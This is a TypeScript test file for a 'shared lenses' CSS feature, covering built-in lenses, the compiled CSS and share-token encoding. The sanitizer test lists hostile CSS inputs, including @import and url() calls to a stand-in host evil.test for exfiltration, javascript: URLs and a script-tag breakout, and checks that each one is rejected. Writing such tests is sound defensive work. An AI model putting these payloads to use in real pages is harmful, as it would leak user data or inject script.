// SPDX-License-Identifier: MIT
import test from 'node:test'
import assert from 'node:assert/strict'
import {
  BUILT_IN_SHARED_LENSES,
  compileSharedLensesCss,
  decodeSharedLens,
  encodeSharedLens,
  sanitizeLensCss,
  type SharedLens,
} from '../../src/shared/lenses.js'

test('BUILT_IN_SHARED_LENSES includes all 4 curated lenses with valid safe CSS', () => {
  const ids = BUILT_IN_SHARED_LENSES.map(l => l.id)
  assert.deepEqual(ids, ['trip-compare', 'senior-simplified', 'privacy-focus', 'no-dark-patterns'])

  const senior = BUILT_IN_SHARED_LENSES.find(l => l.id === 'senior-simplified')
  assert.ok(senior?.actionGuards && senior.actionGuards.length > 0)
  assert.ok(senior.actionGuards[0].selector.includes('delete'))

  const privacy = BUILT_IN_SHARED_LENSES.find(l => l.id === 'privacy-focus')
  assert.ok(privacy?.blurs?.some(s => s.includes('cc-')))

  for (const lens of BUILT_IN_SHARED_LENSES) {
    if (lens.css) assert.ok(sanitizeLensCss(lens.css).length > 0, `${lens.id} CSS should pass sanitization`)
  }
})

test('sanitizeLensCss fails closed on @import, javascript:, expression(), and external url()', () => {
  assert.equal(sanitizeLensCss('.price { color: green !important; }'), '.price { color: green !important; }')
  assert.equal(sanitizeLensCss('@import url("https://evil.test/x.css");'), '')
  assert.equal(sanitizeLensCss('@im/*trick*/port "evil.css";'), '')
  assert.equal(sanitizeLensCss('@\\69mport "evil.css";'), '')
  assert.equal(sanitizeLensCss('a { background: url(https://evil.test/exfil?k=1); }'), '')
  assert.equal(sanitizeLensCss('a { background: url(//evil.test/exfil); }'), '')
  assert.equal(sanitizeLensCss('a { background: url(javascript:alert(1)); }'), '')
  assert.equal(sanitizeLensCss('div { width: expression(alert(1)); }'), '')
  assert.equal(sanitizeLensCss('div { color: red; } </style><script>alert(1)</script>'), '')
  assert.equal(sanitizeLensCss('div { color: red; } /* unclosed comment'), '')
})

test('compileSharedLensesCss compiles only enabled lenses and protects content roots', () => {
  const lenses: SharedLens[] = BUILT_IN_SHARED_LENSES.map(l => ({
    ...l,
    enabled: l.id === 'privacy-focus' || l.id === 'no-dark-patterns',
  }))
  const css = compileSharedLensesCss(lenses)

  assert.ok(css.includes(':not(html):not(body):not(article):not(main):not([role="main"])'))
  assert.ok(css.includes('display: none !important;'))
  assert.ok(css.includes('filter: blur(10px) !important;'))
  assert.ok(!css.includes('rgba(254, 240, 138')) // trip-compare is disabled
})

test('encodeSharedLens and decodeSharedLens round-trip unicode payloads and reject malformed tokens', () => {
  const custom: SharedLens = {
    id: 'tokyo-deals',
    name: 'Tokyo Deals 🗼',
    description: 'Highlights ¥ prices and hides urgency modals',
    scope: 'travel',
    hosts: ['booking.com', 'rakuten.co.jp'],
    policy: 'readonly',
    css: '.price { font-weight: 700 !important; }',
    hides: ['.urgency-banner'],
    blurs: ['[data-sensitive]'],
    actionGuards: [{ id: 'g1', selector: 'button.pay', message: 'Confirm payment' }],
    enabled: true,
    author: 'alice',
    signature: { alg: 'ed25519', keyId: 'k1', value: 'sig-abc' },
  }

  const uri = encodeSharedLens(custom)
  assert.ok(uri.startsWith('vitamin-lens://v1/'))
  const decodedFromUri = decodeSharedLens(uri)
  assert.deepEqual(decodedFromUri, custom)

  const rawToken = uri.slice('vitamin-lens://v1/'.length)
  assert.deepEqual(decodeSharedLens(rawToken), custom)

  assert.equal(decodeSharedLens(''), null)
  assert.equal(decodeSharedLens('vitamin-lens://v1/!!!invalid!!!'), null)
  assert.equal(decodeSharedLens('e30'), null) // "{}" missing required fields
})
